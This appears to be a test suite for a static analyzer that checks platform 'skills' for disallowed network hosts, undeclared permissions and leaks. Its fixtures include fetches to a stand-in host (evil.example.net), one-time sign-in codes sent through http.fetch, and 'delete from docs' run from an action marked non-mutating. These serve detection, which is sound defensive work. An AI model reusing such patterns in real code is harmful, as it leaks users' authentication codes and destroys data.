import { expect, test } from "bun:test"
import { analyze } from "./analyze"
import { lint } from "./lint"
import type { LintSpec } from "./wire"

const limits = { hostCalls: 1, valueBytes: 1, sourceBytes: 1 << 20, files: 10, logLines: 1 }
const spec: LintSpec = {
  functions: [{ name: "run", needs: ["net"], mutates: false }],
  modules: {
    http: { fetch: { need: "net" } },
    devices: { tap: { need: "devices", mutates: true } },
    codes: { wait: {} },
  },
  hosts: ["api.example.com", "*.cdn.example.com"],
  hostArgs: { "http.fetch": 0 },
  packages: null,
  sources: ["codes"],
  sinks: ["log"],
  sends: ["http.*"],
  actions: ["devices"],
}

const messages = (body: string): string[] =>
  analyze({ "index.ts": `import { fn, http, devices, codes, log } from "popcan"\n${body}` }, spec, limits).map(
    (p) => p.message,
  )

test("a clean skill has no problems", () => {
  expect(messages('export const run = fn({}, () => http.fetch("https://a.cdn.example.com/x"))')).toEqual([])
})

test("reports hosts, needs, mutations, leaks and code built at run time", () => {
  expect(messages('export const run = fn({}, () => http.fetch("https://evil.example.net/"))')).toEqual([
    "run calls http.fetch on evil.example.net, which is not in meta.hosts",
  ])
  const tapped = messages("const go = () => devices.tap()\nexport const run = fn({}, () => go())")
  expect(tapped).toContain("run calls devices.tap, which changes things; add mutates: true to its spec")
  expect(tapped).toContain('run calls devices.tap, which needs "devices"; add it to needs')
  expect(messages("const { code } = codes.wait(); log(code)")[0]).toContain("reaches log")
  expect(messages('eval("1"); import(name)')).toHaveLength(2)
})

test("a sign-in code goes nowhere over the network, a token of the site does", () => {
  const sent = "const { code } = codes.wait(); const got = codes.totp()\n"
  for (const call of [
    'http.fetch("https://api.example.com/" + code)',
    'fetch("https://api.example.com/", { body: got.code })',
    'http.fetch("https://api.example.com/", { body: JSON.stringify({ c: codes.wait().code }) })',
  ])
    expect(messages(sent + call)[0]).toContain("a sign-in code reaches http.fetch")
  expect(messages('const a = load(); http.fetch("https://api.example.com/", { headers: { a: a.token } })')).toEqual([])
})

const fetched = (address: string) => messages(`export const run = fn({}, (p) => http.fetch(${address}))`)

test("an address may be joined after its literal host", () => {
  expect(fetched('"https://api.example.com/v1/" + p.id')).toEqual([])
  expect(fetched('"https://api.example.com/v1/" + p.id + "?q=" + p.q')).toEqual([])
  expect(fetched("`https://api.example.com/${p.id}` + p.q")).toEqual([])
  expect(fetched('"https://evil.example.net/" + p.id')).toEqual([
    "run calls http.fetch on evil.example.net, which is not in meta.hosts",
  ])
  for (const address of ['"https://" + p.host + "/x"', 'p.base + "https://api.example.com/"', '"/v1/" + p.id'])
    expect(fetched(address)[0]).toContain("on an address built at run time")
})

test("lint warns about duplicate keys and reports every broken file", () => {
  const found = lint({ "a.ts": "export const o = { a: 1, a: 2 }", "b.ts": "const = 1", "c.json": "{" }, limits)
  expect(found.map((p) => [p.file, p.severity])).toEqual([
    ["b.ts", "error"],
    ["c.json", "error"],
    ["a.ts", "warning"],
  ])
})

const moduleSpec: LintSpec = {
  ...spec,
  functions: [
    { name: "forecast", needs: ["db"], mutates: false },
    { name: "save", needs: ["db"], mutates: false },
    { name: "widget", needs: ["db", "widgets"], mutates: false },
    { name: "scan", needs: ["db", "widgets"], mutates: false },
  ],
  modules: { ...spec.modules, db: { exec: { mutates: true }, query: {} } },
}

const MODULE = `import { source, action, defineWidget, definePage, useSource } from "popcan/widgets"
import { db } from "popcan"
export const forecast = source({ every: "30m" }, async () => (await fetch("https://evil.example.net/")).json())
export const save = action({ mutates: false }, () => db.exec("main", "delete from docs"))
export const scan = definePage({ name: "scan", render: () => { fetch("https://api.example.com/"); return null } })
export default defineWidget({ sizes: ["s"], render: () => useSource(forecast) })
`

test("sources, actions and renders are analyzed, and fetch is http.fetch", () => {
  const found = analyze({ "index.tsx": MODULE }, moduleSpec, limits).map((p) => p.message)
  expect(found).toContain("forecast calls http.fetch on evil.example.net, which is not in meta.hosts")
  expect(found).toContain('forecast calls http.fetch, which needs "net"; add it to needs')
  expect(found).toContain("save calls db.exec, which changes things; add mutates: true to its spec")
  expect(found).toContain('scan calls http.fetch, which needs "net"; add it to needs')
  expect(found.some((m) => m.startsWith("widget "))).toBe(false)
})

test("a render that fetches is caught by lint wherever it is", () => {
  const found = lint({ "index.tsx": MODULE }, limits)
  expect(found.map((p) => [p.line, p.severity, p.message])).toEqual([
    [5, "error", "a render only reads; fetch in a source and use its data"],
  ])
})

test("lint holds a module to the house style", () => {
  const notes = Array.from({ length: 5 }, (_, i) => `// note ${i}`).join("\n")
  const files = {
    "index.tsx": `import { fn } from "popcan"\n${notes}\nexport const size${String.fromCharCode(246)} = fn(() => 1)`,
    "pages/a.tsx":
      'import { definePage } from "popcan/widgets"\nexport default definePage({ title: "A", render: () => null })',
    "test.ts": `${notes}\nexport {}`,
  }
  const found = lint(files, limits, "module").map((p) => [p.file, p.line, p.message])
  expect(found).toEqual([
    ["index.tsx", 1, "a module's index exports its widget as default: export default defineWidget({ … })"],
    ["index.tsx", 5, "almost no comments: say it with names; keep a comment only where the code cannot"],
    ["index.tsx", 7, "names in code are English words in ASCII"],
  ])
  expect(lint(files, limits)).toEqual([])
})

test("the render lint knows a local fetch, a task's run and a render given by name", () => {
  const src = `import { defineWidget, definePage } from "popcan/widgets"
import { db } from "popcan"
const fetch = (n: number) => n * 2
const task = { run: () => 1 }
function draw() {
  db.exec("main", "delete from t")
  return null
}
const load = () => http.get("https://api.example.com/")
export const page = definePage({ title: "P", load, render: draw })
export default defineWidget({ sizes: ["s"], render: () => { fetch(1); task.run(); return null } })
`
  const found = lint({ "index.tsx": src }, limits).map((p) => [p.line, p.severity, p.message])
  expect(found).toEqual([
    [9, "error", "a render only reads; fetch in a source and use its data"],
    [6, "warning", "a render only reads; write in an action"],
  ])
})

test("the weather example of the plan passes with the needs describe gives its source", () => {
  const src = `import { source } from "popcan/widgets"
export const meta = { hosts: ["api.example.com"] }
export const forecast = source({ every: "30m" }, async () => (await fetch("https://api.example.com/v1")).json())
`
  const weather: LintSpec = { ...spec, functions: [{ name: "forecast", needs: ["db", "net"], mutates: false }] }
  expect(analyze({ "index.tsx": src }, weather, limits)).toEqual([])
})
